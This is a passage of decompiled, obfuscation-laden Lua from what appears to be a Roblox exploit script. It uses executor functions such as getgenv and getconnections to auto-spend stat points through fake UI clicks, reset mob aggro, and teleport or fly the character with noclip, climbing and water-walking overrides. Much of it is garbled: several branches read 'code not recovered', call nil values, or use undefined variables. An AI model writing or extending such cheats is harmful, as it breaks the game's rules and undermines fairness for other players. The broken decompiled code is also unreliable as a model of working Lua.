					Humanoid = r4:FindFirstChildOfClass("Humanoid")
					Aggro = r4:FindFirstChild("Aggro")
					if not Humanoid then
						loopExit = 1
						break
					end
					if not Aggro then
						loopExit = 1
						break
					end
					if not Aggro.Value then
						loopExit = 1
						break
					end
					r11 = Aggro:GetAttribute("LastAggro") or 0
					if not (tick() - r11 > 4) then
						loopExit = 1
						break
					end
					Aggro.Value = false
					local ok1, v1_2, v1_3 = gen34()
					if ok1 then
						r4 = v1_3
						continue
					end
					break
				end
				if loopExit == 1 then
					continue
				end
				break
			end
		end
	end
	task.spawn(r3_135)
	if not (getgenv().StrengthLimit) then
		getgenv().StrengthLimit = 0
	end
	local r2_216 = getgenv
	r800002_8 = bit32.bxor(r800002_7, r1_6)
	if r2_216().StrengthLimit == r0 then
		getgenv().StrengthLimit = 0
	end
	r800002_9 = r800002_8 + 421723531
	if not ((getgenv().StaminaLimit) and (getgenv().StaminaLimit ~= r0)) then
		getgenv().StaminaLimit = 0
	end
	if not ((getgenv().DefenseLimit) and (getgenv().DefenseLimit ~= r0)) then
		getgenv().DefenseLimit = 0
	end
	local gunLimit = getgenv().GunLimit
	r3_136 = not gunLimit
	if gunLimit then
		if r800002_9 == 336950761 then
			error("code not recovered")
		end
		(nil)[124] = r65_1
	end
	r3_136[15144516859672] = 0
	r2_220 = getgenv().SwordLimit
	if r2_220 then
		r2_220 = getgenv().SwordLimit
		if r2_220 == r0 then
			r2_220().SwordLimit = 0
		end
	else
		r2_220().SwordLimit = 0
	end
	local function runGetconnections2(Add, main)
		if Add:IsA("TextButton") then
			local AvailableSP = main.TopOptions:FindFirstChild("AvailableSP")
			if AvailableSP then
				if AvailableSP.Text then
					local r6_6 = tonumber(AvailableSP.Text:match("%d+"))
					if r6_6 then
						if r6_6 <= 0 then
							return
						end
						for _, r8_1 in ipairs({
							Add.Activated,
							Add.MouseButton1Click,
							Add.MouseButton1Down,
						}) do
							for _, r11_3 in ipairs(getconnections(r8_1)) do
								if r11_3.Function then
									r11_3.Function()
								end
							end
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local r127_4 = function(...)
		local Statistics = r22.PlayerGui:FindFirstChild("Statistics")
		if not Statistics then
			return
		end
		local main = Statistics:FindFirstChild("Main", true)
		if main then
			local Strength = main.Stats:FindFirstChild("Strength")
			if Strength then
				local Amount = Strength:FindFirstChild("Amount")
				if Amount then
					if Amount.Text then
						local StrengthLimit = getgenv().StrengthLimit
						if StrengthLimit and (StrengthLimit > 0) then
							local r6_3 = tonumber(Amount.Text:match("%d+"))
							if r6_3 then
								if StrengthLimit <= r6_3 then
									return
								end
							elseif StrengthLimit <= 0 then
								return
							end
						end
						local Add = Strength:FindFirstChild("Add")
						if Add then
							return runGetconnections2(Add, main)
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local r128_5 = function(...)
		local Statistics = r22.PlayerGui:FindFirstChild("Statistics")
		if not Statistics then
			return
		end
		local main = Statistics:FindFirstChild("Main", true)
		if main then
			local Stamina = main.Stats:FindFirstChild("Stamina")
			if Stamina then
				local Amount = Stamina:FindFirstChild("Amount")
				if Amount then
					if Amount.Text then
						local StaminaLimit = getgenv().StaminaLimit
						if StaminaLimit and (StaminaLimit > 0) then
							local r6_3 = tonumber(Amount.Text:match("%d+"))
							if r6_3 then
								if StaminaLimit <= r6_3 then
									return
								end
							elseif StaminaLimit <= 0 then
								return
							end
						end
						local child_5 = Stamina:FindFirstChild("Add")
						if child_5 then
							if child_5:IsA("TextButton") then
								local AvailableSP = main.TopOptions:FindFirstChild("AvailableSP")
								if AvailableSP then
									if AvailableSP.Text then
										local r6_6 = tonumber(AvailableSP.Text:match("%d+"))
										if r6_6 then
											if r6_6 <= 0 then
												return
											end
											for _, r8_1 in ipairs({
												child_5.Activated,
												child_5.MouseButton1Click,
												child_5.MouseButton1Down,
											}) do
												for _, r11_3 in ipairs(getconnections(r8_1)) do
													if r11_3.Function then
														r11_3.Function()
													end
												end
											end
											return
										end
										return
									end
									return
								end
								return
							end
							return
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local r129_4 = function(...)
		local Statistics = r22.PlayerGui:FindFirstChild("Statistics")
		if not Statistics then
			return
		end
		local main = Statistics:FindFirstChild("Main", true)
		if main then
			local Defense = main.Stats:FindFirstChild("Defense")
			if Defense then
				local Amount = Defense:FindFirstChild("Amount")
				if Amount then
					if Amount.Text then
						local DefenseLimit = getgenv().DefenseLimit
						if DefenseLimit and (DefenseLimit > 0) then
							local r6_3 = tonumber(Amount.Text:match("%d+"))
							if r6_3 then
								if DefenseLimit <= r6_3 then
									return
								end
							elseif DefenseLimit <= 0 then
								return
							end
						end
						local Add = Defense:FindFirstChild("Add")
						if Add then
							return runGetconnections2(Add, main)
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local r138 = function(...)
		local Statistics = r22.PlayerGui:FindFirstChild("Statistics")
		if not Statistics then
			return
		end
		local main = Statistics:FindFirstChild("Main", true)
		if main then
			local GunMastery = main.Stats:FindFirstChild("GunMastery")
			if GunMastery then
				local Amount = GunMastery:FindFirstChild("Amount")
				if Amount then
					if Amount.Text then
						local r7 = getgenv().GunLimit or 0
						if r7 > 0 then
							local r6_3 = tonumber(Amount.Text:match("%d+"))
							if r6_3 then
								if r7 <= r6_3 then
									return
								end
							elseif r7 <= 0 then
								return
							end
						end
						local Add = GunMastery:FindFirstChild("Add")
						if Add then
							if Add:IsA("TextButton") then
								local AvailableSP = main.TopOptions:FindFirstChild("AvailableSP")
								if AvailableSP then
									if AvailableSP.Text then
										local r6_6 = tonumber(AvailableSP.Text:match("%d+"))
										if r6_6 then
											if r6_6 <= 0 then
												return
											end
											local r11_2 = {}
											local MouseButton1Click = Add.MouseButton1Click
											local MouseButton1Down = Add.MouseButton1Down
											r11_2[1] = Add.Activated
											r11_2[2] = MouseButton1Click
											r11_2[3] = MouseButton1Down
											for _, r8_1 in ipairs(r11_2) do
												local r9_3, r10_3, r11_3 = ipairs(getconnections(r8_1))
												local gen35 = __astra_forgen(r9_3, r10_3, r11_3)
												for _, _, r11_4 in gen35 do
													local loopExit = nil
													while r11_4.Function do
														r11_4.Function()
														local ok2, v2_2, v2_3 = gen35()
														if not (ok2) then
															loopExit = 1
															break
														end
														r11_4 = v2_3
													end
													if loopExit == 1 then
														break
													end
												end
											end
											return
										end
										return
									end
									return
								end
								return
							end
							return
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	local r139_2 = function(...)
		local Statistics = r22.PlayerGui:FindFirstChild("Statistics")
		if not Statistics then
			return
		end
		local main = Statistics:FindFirstChild("Main", true)
		if main then
			local SwordMastery = main.Stats:FindFirstChild("SwordMastery")
			if SwordMastery then
				local Amount = SwordMastery:FindFirstChild("Amount")
				if Amount then
					if Amount.Text then
						local SwordLimit = getgenv().SwordLimit
						if SwordLimit and (SwordLimit > 0) then
							local r6_3 = tonumber(Amount.Text:match("%d+"))
							if r6_3 then
								if SwordLimit <= r6_3 then
									return
								end
							elseif SwordLimit <= 0 then
								return
							end
						end
						local Add = SwordMastery:FindFirstChild("Add")
						if Add then
							return runGetconnections2(Add, main)
						end
						return
					end
					return
				end
				return
			end
			return
		end
		return
	end
	TweenToCFrame = (function(upv2, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv11, upv12, upv13, upv14, upv15, upv16, upv17, upv18, upv19, upv20, upv21, upv22)
		return function(arg1)
			local r7 = arg1 or {}
			local cFrame = r7.CFrame
			local r9 = r7.Speed or 70
			local r11 = r7.Offset or Vector3.zero
			local r12 = r7.StopDistance or 3
			local r13 = r7.TeleportOnClose ~= false
			local r14 = r7.TeleportDistance or 5
			local r15 = r7.Raycast ~= false
			local r1_4 = r7.WalkOnWater ~= false
			if not r7.CancelIfAboveY then
			end
			local cupidStyle = r7.CupidStyle
			local r18 = 266375652
			local r22 = function()
				if cupidStyle then
					upv2()
					return
				end
				upv3(upv4.CFrame)
			end
			if upv5() then
				return
			end
			if upv6.Enabled == true then return end
			if not cFrame then
				return
			end
			if upv4 then
				upv7()
				upv8()
				upv6.Enabled = true
				upv6.ClimbStartTime = nil
				upv6.ClimbTopY = nil
				upv6.ClimbRoseAt = nil
				if cupidStyle then
					getgenv().NoclipOverride = false
					getgenv().OverrideType = ""
				else
					getgenv().NoclipOverride = true
					getgenv().OverrideType = "Noclip"
				end
				getgenv().WaterOverride = true
				if r1_4 then
					getgenv().WaterOverrideType = "Collide"
				else
					getgenv().WaterOverrideType = "NoCollide"
				end
				upv9.PlatformStand = true
				upv9.AutoRotate = false
				local bodyGyro = Instance.new("BodyGyro")
				bodyGyro.P = 200000
				bodyGyro.D = 1000
				bodyGyro.MaxTorque = Vector3.new(1e9, 1e9, 1e9)
				r18 = bit32.bxor(r18, 351377368)
				bodyGyro.Parent = upv4
				local bodyVelocity = Instance.new("BodyVelocity")
				bodyVelocity.MaxForce = Vector3.new(1e9, 1e9, 1e9)
				bodyVelocity.Parent = upv4
				upv6.Gyro = bodyGyro
				upv6.Vel = bodyVelocity
				local r3 = RaycastParams.new()
				r3.FilterDescendantsInstances = { upv10 }
				r3.FilterType = Enum.RaycastFilterType.Exclude
				local heartbeat = upv11.Heartbeat
				local r20 = heartbeat
				local connect = heartbeat.Connect
				local r5 = 19705948
				local r21_1 = function(arg1)
					local state = 1
					local s33, s1, character, s35, s36, s34_1, s800001, s32, s44, s1_1, s11, lookVector, rightVector, s45, s5_1, s800002, s4, s18, s3_3, s21_1, s6_1, s2_3, s3_7, s4_3, s25, s2_16, lookVector2, rightVector2, s6_3, s16_2, s15, s6_6, s16_3, s26, s800002_1, instance, normal, s4_8, s2_23, s7_5, s37_1, s3_11, s10_5, s2_37, s800001_5, s7_8, s35_2, s2_47, s800001_8, localPlayer, s2_52, s5_20, y2, climbTopY, s12_1, s3_23, s4_26, s3_25, s3_28, s1_7, s2_63, s3_4, s4_34, s13_2, s800002_7, s4_11, s13_1, s6_10, s5_12, s14_1, s2_45, s5_18, s800001_4, y3, s5_17, s2_9, s6_13, s7_11, s1_3, s2_50, s2_4, s2_6, s5_4, s2_15, s7_2, s4_1, s5_6, s2_13, s6_5, s2_21, s5_10, s4_30, s800001_13, s3_32, s4_5, s2_19, s7_4, s37, s3_10, s10_3, s2_28, s800001_3, s35_1, s4_9, s13, s6_9, s5_11, s14, instance2, s2_33, s5_15, s2_26, s6_11, s7_7, s1_2, s2_41, s0, s1_4, s2_55, s800001_2, s5_14, y4, s11_1, s6_17, s7_13, s2_54, s800001_9, s2_43, s6_16, s2_10, climbTopY2, s12, s3_18, climbRoseAt, s3_24, s3_22, s800001_12
					while true do
						local function markClimbRose(s12_1)
							upv6.ClimbTopY = y2
							local s3_26 = upv6
							s12_1 = os.clock()
							s3_26.ClimbRoseAt = s12_1
							return s12_1
						end
						local function runLocalPlayer()
							upv6.ClimbStartTime = os.clock()
							upv6.ClimbTopY = upv4.Position.Y
							upv6.ClimbRoseAt = os.clock()
							if s5_20 then
								return nil, "unpack"
							else
								return localPlayer(nil)
							end
						end
						local function setCFrame()
							s6_6 = upv6.Gyro
							s5_20 = CFrame.new
							s3_32 = upv4.Position
							s4_30 = upv4.Position - normal
							s6_6.CFrame = s5_20(s3_32, s4_30)
							if not (upv19) then
								return 3
							end
						end
						local function updateWaterOverride()
							if s4_1 <= r12 then
								error("code not recovered")
							end
							if r15 and s3_4 <= r12 then
								getgenv().WaterOverride = false
								return nil
							end
							upv22()
							if r15 then
								s3_4 = s44.X
								s2_10 = Vector3.new(s3_4, 0, s44.Z)
								s3_4 = s2_10.Magnitude
								if s3_4 > 0.001 then
									s3_4 = bodyVelocity
									s3_4.Velocity = s2_10.Unit * r9
									return
								end
								bodyVelocity.Velocity = Vector3.zero
								error("code not recovered")
							end
							local unit = s44.Unit
							s3_4 = bodyVelocity
							;(nil )("ActionKey")
							s3_4.Velocity = unit * s5_6
							return
						end
						if state == 1 then
							local s1000195 = {}
							s33 = arg1
							s1 = 290122721
							if not (upv6.Enabled) then
								return
							end
							character = upv12.Character
							if not (character) then
								upv8()
								return
							end
							s35 = character
							local findFirstChild = character.FindFirstChild
							s36 = "Humanoid"
							s34_1 = findFirstChild(s35, s36)
							if not (s34_1) then
								upv8()
								return
							end
							if s34_1.Health <= 0 then
								upv8()
								return
							end
							if character ~= upv10 then
								upv8()
								return
							end
							if upv5() then
								upv8()
								return
							end
							local function chooseNextState()
								(nil )("TeleportDistance", s2_3)
								local t1070_479_1 = table.pack((nil )(nil, nil, nil, nil, nil, nil, s32, s33, s34_1, s35, s36, nil, nil, nil, nil, nil, nil, nil, s44, s45, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil))
								local s2_14 = workspace
								s16_2 = r3
								s15 = s3_3
								s6_6 = s2_14:Raycast(s21_1, s15, s16_2)
								if s6_6 then
									state = 116
								else
									local s7_3 = workspace
									s16_2 = r3
									s15 = nil
									s6_6 = s7_3:Raycast(s4, s15, s16_2)
									if s6_6 then
										state = 116
									else
										state = 19
									end
								end
							end
							if r7.CancelIfAboveY then
								if r7.CancelIfAboveY < upv4.Position.Y then
									upv8()
									return
								end
								local s2_1 = cFrame
								local t86_66_1_1 = bit32.band(nil, 4294967295)
								local t86_66_2_1 = bit32.band(t86_66_1_1, 65535)
								s800001 = bit32.band(t86_66_2_1 * 30581 + bit32.lshift(bit32.band(t86_66_2_1 * 0 + bit32.rshift(t86_66_1_1, 16) * 30581, 65535), 16), 4294967295)
								s32 = s2_1.Position + r11
								s44 = s32 - upv4.Position
								upv13(upv4, s32.Y)
								s1_1 = s1 + r5
								if r15 then
									s11 = upv4.Position
									lookVector2 = upv4.CFrame.LookVector
									rightVector2 = upv4.CFrame.RightVector
									local upVector = upv4.CFrame.UpVector
									s45 = r9 * s33
									s5_1 = math.max(5, s45 * 2.5)
									s800002 = 3384568322
									local s6_2 = math.max
									s4 = s5_1 - 2
									local s2_5 = s6_2(3, s4)
									local s16_1 = lookVector2 * math.max(3, s5_1 - 2)
									s18 = s11 + upVector * 1.5
									local s20 = lookVector2 * math.max(3, s5_1 - 2)
									s3_3 = upVector * 1.5
									s21_1 = s11 - s3_3
									s6_3 = math.max
									s2_3 = not not s2_5
									if s2_3 then
										s3_7 = lookVector2 * s6_3(3, s5_1 - 2)
										s4_3 = s11 + rightVector2 * 1.2
										s25 = (lookVector2 - rightVector2 * 0.75).Unit * s5_1
										s2_16 = 0.5
										state = 244
									else
										chooseNextState()
									end
								else
									state = 93
								end
							else
								local s2 = cFrame
								local t86_55_1_1 = bit32.band(nil, 4294967295)
								local t86_55_2_1 = bit32.band(t86_55_1_1, 65535)
								s800001 = bit32.band(t86_55_2_1 * 30581 + bit32.lshift(bit32.band(t86_55_2_1 * 0 + bit32.rshift(t86_55_1_1, 16) * 30581, 65535), 16), 4294967295)
								s32 = s2.Position + r11
								s44 = s32 - upv4.Position
								upv13(upv4, s32.Y)
								s1_1 = s1 + r5
								if r15 then
									s11 = upv4.Position
									lookVector = upv4.CFrame.LookVector
									rightVector = upv4.CFrame.RightVector
									local upVector = upv4.CFrame.UpVector
									s45 = r9 * s33
									s5_1 = math.max(5, s45 * 2.5)
									s800002 = 3384568322
									local s6 = math.max
									s4 = s5_1 - 2
									local s2_2 = s6(3, s4)
									local s16 = lookVector * math.max(3, s5_1 - 2)
									s18 = s11 + upVector * 1.5
									local s20 = lookVector * math.max(3, s5_1 - 2)
									s3_3 = upVector * 1.5
									s21_1 = s11 - s3_3
									s6_1 = math.max
									s2_3 = not not s2_2
									if s2_3 then
										s3_7 = lookVector * s6_1(3, s5_1 - 2)
										s4_3 = s11 + rightVector * 1.2
										s25 = (lookVector - rightVector * 0.75).Unit * s5_1
										s2_16 = 0.5
										state = 244
									else
										chooseNextState()
									end
								else
									state = 93
								end
							end
						elseif state == 244 then
							s25(nil, nil, nil, nil, nil, nil, s32, s33, s34_1, s35, s36, nil, nil, nil, nil, nil, nil, nil, s44, s45, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil, nil)
							bit32.bxor(s2_16, 329534617)
							bit32.bxor(s3_7, nil)
							bit32.bxor(nil, s4_3)
							return "match", nil , "AddToggle"
						elseif state == 116 then
							if s6_6.Instance then
								instance = s6_6.Instance
								normal = s6_6.Normal
								s4_5 = instance.CollisionGroup:match("Barrier") ~= nil
								s800002_1 = s800002 - s800001
								s2_19 = upv15(instance)
								s7_4 = instance.Transparency == 1
								if s7_4 then
									s7_4 = not s2_19
								end
								local s10_2 = math.abs
								local t1028_907_1 = table.pack(normal:Dot(Vector3.new(0, 1, 0)))
								s37 = table.pack(table.unpack(t1028_907_1, 1, t1028_907_1.n))
								s3_10 = s10_2(table.unpack(t1028_907_1, 1, t1028_907_1.n)) >= 0.75
								s10_3 = instance.Parent:FindFirstChild("Humanoid") ~= nil
								if not (s10_3) then
									s10_3 = instance.Parent.Parent
									if s10_3 then
										s10_3 = instance.Parent.Parent:FindFirstChild("Humanoid") ~= nil
										s1_1 = s1_1 + r5 - 75020701
									end
								end
								s2_28 = not s4_5
								if s4_5 then
									state = 130
								else
									local function chooseNextState2()
										upv6.ClimbStartTime = nil
										upv6.ClimbTopY = nil
										upv6.ClimbRoseAt = nil
										s1_1 += r5
										s1_1 -= 75020701
										s4_9 = { upv10 }
										s13 = RaycastParams.new()
										s13.FilterType = Enum.RaycastFilterType.Exclude
										s6_9 = 15
										s5_11 = 1
										s14 = nil
										if 1 <= 0 then
											if s5_11 >= s6_9 then
												state = 143
											else
												state = 154
											end
										else
											if s5_11 <= s6_9 then
												state = 143
											else
												state = 154
											end
										end
									end
									if s7_4 then
										chooseNextState2()
									else
										if s3_10 then
											chooseNextState2()
										else
											if s10_3 then
												chooseNextState2()
											else
												isClimbingWall = true
												s10_3 = upv4.CFrame.UpVector
												local cFrame = upv4.CFrame
												local s4_12 = r5
												local t401_1126_1_1 = bit32.band(s800002_1, 4294967295)
												local t401_1126_2_1 = bit32.band(s4_12, 4294967295)
												local t401_1126_3_1 = bit32.band(t401_1126_1_1, 65535)
												local t401_1126_4_1 = bit32.rshift(t401_1126_1_1, 16)
												local t401_1126_5_1 = bit32.band(t401_1126_2_1, 65535)
												s800002_1 = bit32.band(t401_1126_3_1 * t401_1126_5_1 + bit32.lshift(bit32.band(t401_1126_3_1 * bit32.rshift(t401_1126_2_1, 16) + t401_1126_4_1 * t401_1126_5_1, 65535), 16), 4294967295)
												s18 = cFrame.LookVector
												s2_28 = 15 * s33
												s7_4 = math.max
												s1_1 += r5
												s3_10 = r5
												state = 130
											end
										end
									end
								end
							else
								upv6.ClimbStartTime = nil
								upv6.ClimbTopY = nil
								upv6.ClimbRoseAt = nil
								s800002_1 = 3611856774
								s4_9 = { upv10 }
								s13 = RaycastParams.new()
								s13.FilterType = Enum.RaycastFilterType.Exclude
								s6_9 = 15
								s5_11 = 1
								s14 = nil
								if 1 <= 0 then
									if s5_11 >= s6_9 then
										state = 143
									else
										state = 154
									end
								else
									if s5_11 <= s6_9 then
										state = 143
									else
										state = 154
									end
								end
							end
						elseif state == 130 then
							local t1037_1035_1_1 = bit32.band(s800001, 4294967295)
							local t1037_1035_2_1 = bit32.band(s3_10, 4294967295)
							local t1037_1035_3_1 = bit32.band(t1037_1035_1_1, 65535)
							local t1037_1035_4_1 = bit32.rshift(t1037_1035_1_1, 16)
							local t1037_1035_5_1 = bit32.band(t1037_1035_2_1, 65535)
							s800001_3 = bit32.band(t1037_1035_3_1 * t1037_1035_5_1 + bit32.lshift(bit32.band(t1037_1035_3_1 * bit32.rshift(t1037_1035_2_1, 16) + t1037_1035_4_1 * t1037_1035_5_1, 65535), 16), 4294967295)
							s7_8 = s7_4(0.5, s2_28 * 1.5)
							if s800001_3 ~= 429204428 then
								s37 = upv4.Position + s10_3 * 5
								s35_1 = workspace:Raycast(s37, s18 * s5_1, r3)
								s2_47 = upv14
								if s2_47 then
									upv14(s37, s18 * s5_1, Color3.new(1, 1, 1))
									local function chooseNextState3()
										r22()
										local s4_14 = Vector3.new(s11.X, upv4.Position.Y + 10, s11.Z) + s18 * math.max(1.5, s45 * 2)
										local s800001_6 = bit32.bor(s800001_3, r5)
										s11 = upv17(upv4, s4_14)
										local rotation = upv4.CFrame.Rotation
										upv4.CFrame = CFrame.new(s11) * rotation
										upv18()
										s800001 = s800001_6 - 2409443407 + 3918745578
										s800002_1 -= 3261234600
										s1_1 -= 75020701
										s4_9 = { upv10 }
										s13 = RaycastParams.new()
										s13.FilterType = Enum.RaycastFilterType.Exclude
										s6_9 = 15
										s5_11 = 1
										s14 = nil
										if 1 <= 0 then
											if s5_11 >= s6_9 then
												state = 143
											else
												state = 154
											end
										else
											if s5_11 <= s6_9 then
												state = 143
											else
												state = 154
											end
										end
									end
									if s35_1 then
										if s35_1.Instance then
											localPlayer = game.Players.LocalPlayer
											s2_52 = upv16
											if s2_52 then
												s5_20 = rawget(upv16, "ClimbingObject")
												if upv6.ClimbStartTime then
													if s5_20 then
														return nil, "unpack"
													else
														if nil < "WaitForChild" then
															y2 = upv4.Position.Y
															climbTopY2 = upv6.ClimbTopY
															if climbTopY2 then
																s12 = 0.5
																if climbTopY2 + s12 < y2 then
																	s12 = markClimbRose(s12)
																end
																s3_18 = os.clock()
																climbRoseAt = upv6.ClimbRoseAt
																local function chooseNextState4()
																	if s5_20 then
																		if s5_20.Enabled then
																			if not (s5_20.Enabled) then
																				local s3_29 = s6_6.Position + normal * s7_8
																				upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
																			end
																			bodyVelocity.Velocity = Vector3.zero
																			if upv6.Gyro then
																				s6_6 = upv6.Gyro
																				s5_20 = CFrame.new
																				s3_32 = upv4.Position
																				s4_30 = upv4.Position - normal
																				s6_6.CFrame = s5_20(s3_32, s4_30)
																				if not (upv19) then
																					return 3
																				end
																			else
																			end
																			return 3
																		else
																			pcall(function()
																				require(localPlayer.Backpack.InputCallbacks.Climb).PC_Activate(upv16)
																			end)
																			state = 224
																		end
																	else
																		local s3_29 = s6_6.Position + normal * s7_8
																		upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
																		bodyVelocity.Velocity = Vector3.zero
																		if upv6.Gyro then
																			s6_6 = upv6.Gyro
																			s5_20 = CFrame.new
																			s3_32 = upv4.Position
																			s4_30 = upv4.Position - normal
																			s6_6.CFrame = s5_20(s3_32, s4_30)
																			if not (upv19) then
																				return 3
																			end
																		else
																		end
																		return 3
																	end
																end
																if climbRoseAt then
																	s3_22 = (s3_18 - climbRoseAt) > (getgenv().ClimbStallWait or 0.5)
																	local climbStartTime = upv6.ClimbStartTime
																	local s4_25 = os.clock() - climbStartTime
																	if not (getgenv().ClimbGiveUp) then
																	end
																	if s3_22 then
																		state = 230
																	else
																		local exitBranch = chooseNextState4()
																		if exitBranch == 3 then
																			return
																		end
																	end
																else
																	s3_24 = (s3_18 - s12()) > (getgenv().ClimbStallWait or 0.5)
																	local climbStartTime = upv6.ClimbStartTime
																	local s4_27 = os.clock() - climbStartTime
																	if not (getgenv().ClimbGiveUp) then
																	end
																	if s3_24 then
																		state = 230
																	else
																		local exitBranch = chooseNextState4()
																		if exitBranch == 3 then
																			return
																		end
																	end
																end
															else
																return nil, "unpack"
															end
														else
															state = 202
														end
													end
												else
													return runLocalPlayer()
												end
											else
												error("code not recovered")
												s2_52()
												return nil, "AutoFishing"
											end
										else
											chooseNextState3()
										end
									else
										chooseNextState3()
									end
								else
									state = 133
								end
							else
								return nil, "unpack"
							end
						elseif state == 230 then
							local s800001_13 = s800001_12
							r22()
							local s3_33 = s11 + -normal * 5
							s4_30 = upv4.Position.Y
							local tmp1 = workspace:Raycast(Vector3.new(s3_33.X, s4_30 + 500, s3_33.Z), Vector3.new(0, -2000, 0), r3)
							if tmp1 then
								s800001_13 = 87326801
								if tmp1.Instance then
									s3_32 = s800001_13 ~= 6326672
									state = 238
								else
									state = 232
								end
							else
								state = 232
							end
							s800001_13 = s800001_13
						elseif state == 232 then
							local position = instance.Position
							s15[nil] = "fromOffset"
							local y = instance.Size.Y
							local s12_8 = Vector3.new(s11.X, position + y + 3, s11.Z) + -normal * 5
							if nil then
								if nil <= nil then
									error("code not recovered")
								end
								error("code not recovered")
							end
							error("code not recovered")
						elseif state == 224 then
							if s5_20 then
								if not (s5_20.Enabled) then
									local s3_29 = s6_6.Position + normal * s7_8
									upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
								end
							else
								local s3_29 = s6_6.Position + normal * s7_8
								upv4.CFrame = CFrame.new(s3_29, s3_29 - normal)
							end
							bodyVelocity.Velocity = Vector3.zero
							if upv6.Gyro then
								local exitBranch = setCFrame()
								if exitBranch == 3 then
									return
								end
							else
							end
							return
						elseif state == 202 then
							error("code not recovered")
						elseif state == 143 then
							while true do
								s13.FilterDescendantsInstances = s4_9
								s14 = workspace:Raycast(s11, Vector3.new(0, -2000, 0), s13)
								if s14 then
									if s14.Instance then
										instance2 = s14.Instance
										s2_33 = instance2.CollisionGroup:match("Barrier") ~= nil
										s5_15 = upv15(instance2)
										local function computeResult8()
											if s5_15 then
												return 1
											else
												table.insert(s4_9, instance2)
												s14 = nil
												if R_1 <= 0 then
													if v_1 >= q_1 then
														return 2
													else
														return 1
													end
												else
													if v_1 <= q_1 then
														return 2
													else
														return 1
													end
												end
											end
										end
										if instance2.Transparency == 1 then
											local exitBranch = computeResult8()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										else
											if not instance2.CanCollide then
												local exitBranch = computeResult8()
												if exitBranch == 1 then
													break
												elseif exitBranch == 2 then
													continue
												end
											else
												if s2_33 then
													local exitBranch = computeResult8()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												else
													break
												end
											end
										end
									else
										break
									end
								else
									break
								end
							end
							state = 154
						elseif state == 154 then
							if s14 then
								if s14.Instance then
									s800001_2 = s800001 // r5
									s5_14 = upv20(s14.Position.Y + (r7.HoverHeight or 3), s32.Y)
									y4 = upv4.Position.Y
									if y4 <= s5_14 then
										s11_1 = Vector3.new(s11.X, s5_14, s11.Z)
									else
										s11_1 = Vector3.new(s11.X, math.max(s5_14, y4 - math.max(r9 * s33 * 2, 3)), s11.Z)
										s800002_1 = bit32.bxor(s800002_1 - s1_1, 1782882541)
									end
									s800001 = s800001_2 + 3925072198
									local s3_16 = upv17
									local s9_5 = upv17(upv4, s11_1)
									s2_26 = upv4
									local rotation = upv4.CFrame.Rotation
									s6_17 = CFrame.new(s9_5) * rotation
									s7_13 = s800002_1
									if not s3_16 then
										state = 191
									else
										s1_3 = s1_1 + s7_13
										s2_26.CFrame = s6_17
										s3_4 = upv4.AssemblyLinearVelocity.X
										s2_54 = s1_3 + 90562972 == 468160822
										if s16_2 <= s37 then
											s44 = s32 - s2_54
											s1_4 = s1_3 + 608089949
											s2_55 = 1152662607
											s800001_9 = s2_55
											s800002_1 = 3674764827
											s2_43 = Vector3.new(s44.X, 0, s44.Z)
											if s2_43 then
												s3_4 = s2_43.Magnitude
												s4_1 = s44.Magnitude
												if s4_1 == 0 then
													s4_1 = 0.001
												end
												local s2_59 = Vector3.new
												local s5_22 = r5
												local t1611_2506_1_1 = bit32.band(s800001_9, 4294967295)
												local t1611_2506_2_1 = bit32.band(s5_22, 4294967295)
												local t1611_2506_3_1 = bit32.band(t1611_2506_1_1, 65535)
												local t1611_2506_4_1 = bit32.rshift(t1611_2506_1_1, 16)
												local t1611_2506_5_1 = bit32.band(t1611_2506_2_1, 65535)
												s800001 = bit32.band(t1611_2506_3_1 * t1611_2506_5_1 + bit32.lshift(bit32.band(t1611_2506_3_1 * bit32.rshift(t1611_2506_2_1, 16) + t1611_2506_4_1 * t1611_2506_5_1, 65535), 16), 4294967295)
												bodyGyro.CFrame = CFrame.new(upv4.Position, (s2_59(s32.X, upv4.Position.Y, s32.Z)))
												s5_6 = s1_4 + r5
												s1_1 = s5_6
												if r13 then
													if s4_1 <= r14 then
														getgenv().ForceDisableFastWalk = true
														s2_26 = getgenv()
														state = 191
													else
														if s3_4 <= r14 then
															getgenv().ForceDisableFastWalk = true
															s2_26 = getgenv()
															state = 191
														else
															return updateWaterOverride()
														end
													end
												else
													return updateWaterOverride()
												end
											else
												s6_16 = 0
												state = 194
											end
										else
											s0 = nil + 30
											state = 170
										end
									end
								else
									state = 156
								end
							else
								state = 156
							end
						elseif state == 191 then
							s2_26.WaterOverride = false
							upv21()
							s2_43 = getgenv()
							s6_16 = getgenv().TpFaceMouseOn
							while true do
								upv70[nil] = "Speed"
								if not (nil <= nil) then
									state = 194
									break
								end
							end
						elseif state == 194 then
							s2_43.TpFaceMouseOn = s6_16 + 1
							r22()
							upv4.CFrame = cFrame + r11
							upv4.AssemblyLinearVelocity = Vector3.zero
							error("code not recovered")
						elseif state == 170 then
							local s70 = bit32.band(s0, nil )
							local s0_1 = nil + 3
							;(nil )(table.unpack(nil, 1, (nil).n))
							s0_1[s70] = nil
							while true do
								(nil )(s26, nil)
							end
						elseif state == 156 then
							local s3_12 = upv17
							local s9_3 = upv17(upv4, s11)
							s2_26 = upv4
							local rotation = upv4.CFrame.Rotation
							s6_11 = CFrame.new(s9_3) * rotation
							s7_7 = s800002_1
							if not s3_12 then
								state = 191
							else
								s1_2 = s1_1 + s7_7
								s2_26.CFrame = s6_11
								local s6_15 = Vector3.new
